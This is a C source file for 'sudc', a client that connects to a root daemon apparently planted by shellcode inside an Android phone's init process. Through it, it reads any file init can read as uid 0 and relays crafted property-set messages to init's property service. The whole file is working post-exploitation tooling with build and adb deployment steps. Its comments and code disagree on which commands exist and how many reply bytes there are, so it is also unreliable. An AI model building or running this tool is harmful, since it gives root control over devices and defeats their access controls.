/* sudc — su-daemon client (anomia r19).
 * Connects to the root service the r33 shellcode runs inside init (abstract namespace @anomia),
 * sends one command, prints the reply. Runs in the shell domain; the policy
 * grants shell->init unix_stream_socket connectto (measured from the phone's
 * own policy with setools).
 *
 * Commands (v1):
 *   I            identity reply from the daemon ("uid=0 (init) anomia-sud r19")
 *   M<name>      create /dev/<name> — root action proof, visible to `adb shell ls /dev`
 *
 * Build: clang --target=aarch64-linux-android29 -static -O2 sudc.c -o sudc
 * Push:  adb push sudc /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/sudc
 * Run:   adb shell /data/local/tmp/sudc I
 */
#include <sys/socket.h>
#include <sys/un.h>
#include <stddef.h>
#include <unistd.h>
#define P_SOCK_ADDR "/dev/socket/property_service"
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "usage: sudc <cmd>\n  I              daemon identity\n  C<path>        READ ANY init-readable file as uid 0 (streams to stdout)\n  P<name>=<val>  set property, init protocol v2\n");
        return 2;
    }
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }
    struct sockaddr_un a;
    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    a.sun_path[0] = '\0';   /* abstract namespace: no node, no label checks */
    strcpy(a.sun_path + 1, "anomia");
    socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen("anomia"));
    if (connect(fd, (struct sockaddr *)&a, alen) < 0) {
        perror("connect @anomia (abstract; is the daemon live? run the ritual)");
        return 1;
    }
    char buf[512];
    memset(buf, 0, sizeof(buf));
    static char msg[256];          /* init's message, OPCODE-FREE (frame 3) */
    memset(msg, 0, sizeof(msg));
    uint32_t msglen = 0;
    if (argv[1][0] == 'P' || argv[1][0] == 'Q') {
        /* r46: frame 3 = the message ALONE. r47: TWO official protocols
           through the same proven-open door - P = v2 (cmd=2, len-prefixed),
           Q = v1 legacy (cmd=1, fixed name[92]+value[92]). The daemon's
           relay does not parse frame 3, so Q rides the P dispatch. */
        char *eq = strchr(argv[1] + 1, '=');
        if (!eq) { fprintf(stderr, "P needs name=value\n"); return 2; }
        *eq = 0;
        const char *name = argv[1] + 1, *value = eq + 1;
        size_t nl = strlen(name), vl = strlen(value);
        if (nl >= 92 || vl >= 92) { fprintf(stderr, "name/value too long\n"); return 2; }
        buf[0] = 'P';              /* frame 1: daemon dispatch opcode (both) */
        uint32_t off = 0;
        if (argv[1][0] == 'P') {
            uint32_t cmd = 2, l;
            memcpy(msg + off, &cmd, 4); off += 4;
            l = (uint32_t)nl; memcpy(msg + off, &l, 4); off += 4;
            memcpy(msg + off, name, nl); off += (uint32_t)nl;
            l = (uint32_t)vl; memcpy(msg + off, &l, 4); off += 4;
            memcpy(msg + off, value, vl); off += (uint32_t)vl;
        } else {
            uint32_t cmd = 1;
            memcpy(msg + off, &cmd, 4); off += 4;
            memcpy(msg + off, name, nl); off += 92;
            memcpy(msg + off, value, vl); /* value[92], zero-padded */
        }
        msglen = off;
        memcpy(buf + 1, msg, msglen);
    } else {
        strncpy(buf, argv[1], 254);
        memset(buf + strlen(buf) + 1, 0, sizeof(buf) - strlen(buf) - 1);
    }
    if (write(fd, buf, 256) != 256) { perror("write"); return 1; }
    long total = 0;
    int n;
    if (argv[1][0] == 'P' || argv[1][0] == 'Q') {
        /* frame 2: [alen][family=1 LE][path NUL] - the client's EXACT address */
        char pbuf[256]; memset(pbuf, 0, sizeof(pbuf));
        size_t plen = strlen(P_SOCK_ADDR);
        pbuf[0] = (char)(2 + plen + 1);
        pbuf[1] = 0x01; pbuf[2] = 0x00;
        memcpy(pbuf + 3, P_SOCK_ADDR, plen + 1);
        if (write(fd, pbuf, 256) != 256) { perror("write addr"); return 1; }
        /* frame 3: the message ALONE - no opcode byte in init's sight */
        if (write(fd, msg, 256) != 256) { perror("write msg"); return 1; }
        /* microscope reply: 20 raw bytes */
        /* the property service's verdict: 4 raw bytes, 0 = accepted */
        n = (int)read(fd, buf, 20);
        if (n == 20) {
            int32_t w[5];
            for (int i = 0; i < 5; i++)
                w[i] = (int32_t)((unsigned char)buf[i*4] | ((unsigned char)buf[i*4+1] << 8)
                       | ((unsigned char)buf[i*4+2] << 16) | ((unsigned char)buf[i*4+3] << 24));
            printf("verdict=%d socket=%d connect=%d write=%d read=%d\n",
                   w[0], w[1], w[2], w[3], w[4]);
            if (w[4] == 0 && w[3] > 0)
                printf("v1 protocol: init closed WITHOUT a verdict - per Google's\n"
                       "client this counts as SUCCESS; check with getprop now.\n");
            #define ENAME(e) (e == -2 ? "ENOENT - address/path wrong" : \
                e == -13 ? "EACCES - the law" : e == -22 ? "EINVAL" : \
                e == -38 ? "ENOSYS - syscall refused" : \
                e == -111 ? "ECONNREFUSED - door silent" : "see errno tables")
            if (w[1] == -1) printf("failed at SOCKET (errno %d = %s)\n", w[0], ENAME(w[0]));
            else if (w[2] < 0) printf("failed at CONNECT (errno %d = %s)\n", w[0], ENAME(w[0]));
            else if (w[3] <= 0) printf("failed at WRITE (ret %d, errno %d = %s)\n", w[3], w[0], ENAME(w[0]));
            else if (w[4] <= 0) printf("failed at READ (ret %d, errno %d = %s)\n", w[4], w[0], ENAME(w[0]));
            #undef ENAME
            else if (w[0] == 0) printf("property set ACCEPTED\n");
            else if (w[0] == 16) printf("INVALID NAME\n");
            else if (w[0] == 20) printf("INVALID VALUE\n");
            else if (w[0] == 24) printf("PERMISSION DENIED - the law blocked it\n");
            else if (w[0] == 30) printf("INVALID CMD (message shape wrong)\n");
            else if (w[0] == 36) printf("SET FAILED\n");
            else if (w[0] < 0) printf("negative verdict = errno from the road\n");
        } else printf("(no verdict — connection closed early, got %d bytes)\n", n);
    } else {
        while ((n = (int)read(fd, buf, sizeof(buf))) > 0) {
            fwrite(buf, 1, (size_t)n, stdout);
            total += n;
        }
        if (total == 0) printf("(no reply — daemon accepted but wrote nothing)\n");
        else if (total == 4) {
            int32_t v = (int32_t)((unsigned char)buf[0] | ((unsigned char)buf[1] << 8)
                     | ((unsigned char)buf[2] << 16) | ((unsigned char)buf[3] << 24));
            if (v >= -4095 && v < 0)
                printf("open FAILED, errno %d = %s\n", v,
                    v == -2 ? "ENOENT - not present in the daemon's view"
                  : v == -6 ? "ENXIO - present but not openable as a file"
                  : v == -13 ? "EACCES - the law"
                  : v == -21 ? "EISDIR - it is a directory (so it EXISTS)"
                  : v == -20 ? "ENOTDIR - a path part is not a directory"
                  : "see errno tables");
            else { fwrite(buf, 1, 4, stdout); if (isatty(1)) printf("\n"); }
        }
        else if (isatty(1)) printf("\n");
    }
    close(fd);
    return 0;
}
